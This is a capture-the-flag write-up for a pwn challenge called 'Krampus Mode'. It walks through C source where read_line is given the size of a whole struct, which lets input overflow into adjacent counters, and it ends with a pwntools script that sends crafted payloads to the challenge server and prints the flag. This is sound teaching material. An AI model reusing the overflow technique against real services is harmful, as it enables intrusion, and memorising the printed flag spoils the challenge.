### Krampus Mode
---

In this challenge we are provided with a C-code source file, a binary to test against, and the remote IP/port to exploit after figuring out the solution.



```terminal
ldb33㉿kali $ ./sleigh_terminal

  .  `  *   .    '  .   *  `   .  '   *  .   `  . 
 *   .  '  .   *    `  .   '  *   .  `   .  *   ' .
   `  .   *   N O R T H   P O L E   *  .   `  *  .
 .  *   `  .   '    S L E I G H   .  '   *   .  ` .
  '  .  *   .   `    T E R M I N A L  *   .  '  . *
 .   *  .   `  .  *   .  '   .  `  *   .   '  .  * 
*  .  '   [ K R A M P U S   M O D E ]   `  .  *  .
  `  .  *   .  '   .  `   *   .  '  .   `   *  .  '

Save Christmas! We must flip Santa back...

[1] Inspect sleigh
[2] Send letter
[3] Replace coal
[4] Check status
[5] Feed reindeer
[6] Abort
> 
```

Let's take a look at the source code. This `read_line` function reads one byte (size of char) at a time until there is a newline. It places the bytes into the buffer, up to a maximum of `store_max` bytes.

```c
static size_t read_line(char *buf, size_t store_max)
{
    size_t i = 0;
    char   c;
    for (;;) {
        ssize_t r = read(0, &c, 1);
        if (r <= 0) exit(0);
        if (c == '\n') break;
        if (i < store_max) buf[i++] = c;
    }
    return i;
}
```

This is the function for the **Send letter** option.

```c
static void send_letter(void)
{
    struct {
        char          letter[64];
        volatile long santa;
        volatile long krampus;
    } st;
    st.santa   = santa_points;
    st.krampus = krampus_points;

    printf("What would you like to write to Santa?\n> ");
    size_t n = read_line(st.letter, sizeof st);

    puts("Santa's reading your letter! Given his age, please be patient...");
    slow_print(st.letter, n, LETTER_READ_SECONDS);

    st.santa   = clamp(st.santa + 1, 0, 100);
    st.krampus = clamp(st.krampus - 1, 0, 100);

    santa_points   = st.santa;
    krampus_points = st.krampus;

    printf("One piece of Santa's soul has been restored! "
           "(Santa is now %ld%% himself)\n", santa_points);
}
```

What stands out immediately is that on line 12 in this code block, the program is reading into just part of the struct, but passing the size of the entire struct. The problem is that the size of the struct is of course bigger than the buffer, because the struct contains the whole buffer + extra. This means that we can fill the whole buffer, and overflow into the rest of the struct, so we control both `santa_points` and `krampus_points`.

Next, we take a look at the **Replace coal** function

```c
static void replace_coal(void)
{
    struct {
        char          name[64];
        volatile long coal_box;
        volatile long gift_box;
    } lbl;
    lbl.coal_box = coal;
    lbl.gift_box = gifts;

    printf("What name should go on the gift label?\n> ");
    read_line(lbl.name, sizeof lbl);

    sleep(COAL_SLEEP);
    if (lbl.coal_box > 0) {
        lbl.coal_box--;
        lbl.gift_box++;
    }
    coal  = lbl.coal_box;
    gifts = lbl.gift_box;

    printf("You successfully snuck up to the sleigh, removed one piece of coal "
           "and replaced it with a gift! Only %ld pieces of coal left!\n", coal);
}
```

Same story, the size is too large for the 64 byte buffer.

Now we take a look at the `KIDS` definition and the **Check status** function.

```c
#define KIDS 2000000000L

static void check_status(void)
{
    if (santa_points < 100 || krampus_points > 0) {
        puts("I see you've been naughty, it's coal for you!");
        printf("Santa is only %ld%% himself and still %ld%% Krampus, he cannot "
               "feel the joy of Christmas just yet.\n",
               santa_points, krampus_points);
        return;
    }
    if (coal != 0 || gifts != KIDS) {
        puts("Santa's himself again -- but the sleigh is still loaded with coal "
             "and the children have no presents. The spirit of Christmas can't "
             "flow until every kid gets a gift, not a lump of coal.");
        printf("The sleigh holds %ld gifts and %ld pieces of coal; %ld children "
               "are counting on you.\n", gifts, coal, KIDS);
        return;
    }
    printf("Ho, ho, hooo! Saying you've been nice after saving Christmas "
           "is an understatement. Take this early gift! ");
    print_flag();
}
```

Our conditions to reach `print_flag()` are:
- `santa_points >= 100`
- `krampus_points <= 0`
- `coal == 0`
- `gifts == 2000000000`

We control all these four variables in two buffer overflows.

To overflow the values in the `send_letter()` function, we simply write any 64 bytes to the buffer, then the value to overflow into `santa_points`, followed by the value to overflow into `krampus_points`.

To meet the condition, our payload becomes:
```py
# Any 64 bytes + santa_points + krampus_points
payload = "A"*64 + 100 + 0
```

But we can't just send it as a string, and that's where the python library **pwntools** makes things a lot easier. It provides functions to pack integers into byte string values that we can send to get the expected behaviour.

First we need to know if the binary is 32 or 64-bit

```terminal
ldb33㉿kali $ file sleigh_terminal
sleigh_terminal: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=a6d25c2a1006d99e7b08940da0406a738d9707f2, for GNU/Linux 3.2.0, with debug_info, not stripped
```

It is a 64-bit binary. In C, technically the `long` data type is **at least** 4 bytes, but it could be more. I believe on 64-bit Linux systems the `long` data type is gonna be 8 bytes. When I code in C, I usually use types like `int32_t` and `uint_8t` to be sure I get the sizes I want, if that is important.

We can use pwntools function `p64()` to format our value as a 64-bit (8 byte) byte string.

```python
from pwn import *

payload = "A" * 64 + p64(100) + p64(0)
```

For the coal part, the solution is similar, except for these lines:
```c
lbl.coal_box--;
lbl.gift_box++;
```

Before storing our input, the coal values are decreased by 1 and the gift value is increased by 1. So we need to consider that in our payload to get the correct values.

```python
# fill the buffer + (coal+1) + (gifts-1)
payload = b'A'*64 + p64(1) + p64(2000000000-1)
```

Now we just need to script this up and collect the flag. Pwntools has a lot of functions for making everything we need easier, like opening remote connections and sending/waiting for input. `process()` is used to open a process on your machine, while `remote()` is used to open a remote connection. 

I added a lot of comments to my script to explain the purpose, additionally [here](https://docs.pwntools.com/en/stable/about.html){:target="_blank"} is the pwntools docs.

```python
from pwn import * 

# p = process("./sleigh_terminal")
p = remote("krampus-mode.samurai.nu", 7331)

# Wait for prompt
p.recvuntil(b'> ')

# "Send letter" option
p.sendline(b'2')

# fill buffer + santa_points + krampus_points
payload = b'A'*64 + p64(100) + p64(0)
p.sendline(payload)

# Wait for prompt
p.recvuntil(b'> ')

# "Replace coal" option
p.sendline(b'3')

# Wait for prompt
p.recvuntil(b'> ')

# fill the buffer + (coal+1) + (gifts-1)
payload = b'A'*64 + p64(1) + p64(2000000000-1)
p.sendline(payload)

# Wait for prompt
p.recvuntil(b'> ')

# "Status check" option
p.sendline(b'4')

# I used DEBUG cli argument to see the output
# if you don't then you need to receive the output here to see the flag
```


> Tip! Run your pwntools exploit scripts with the DEBUG command line argument to see everything that's going on, like bytes sent and received.
{: .prompt-tip }

<img src="/krampus_mode/flag.png" alt="Running the exploit script" width="800">
_Running the exploit script_

Flag: `O24{kr4mpus_g0t_pwn3d_merry_0verfl0w}`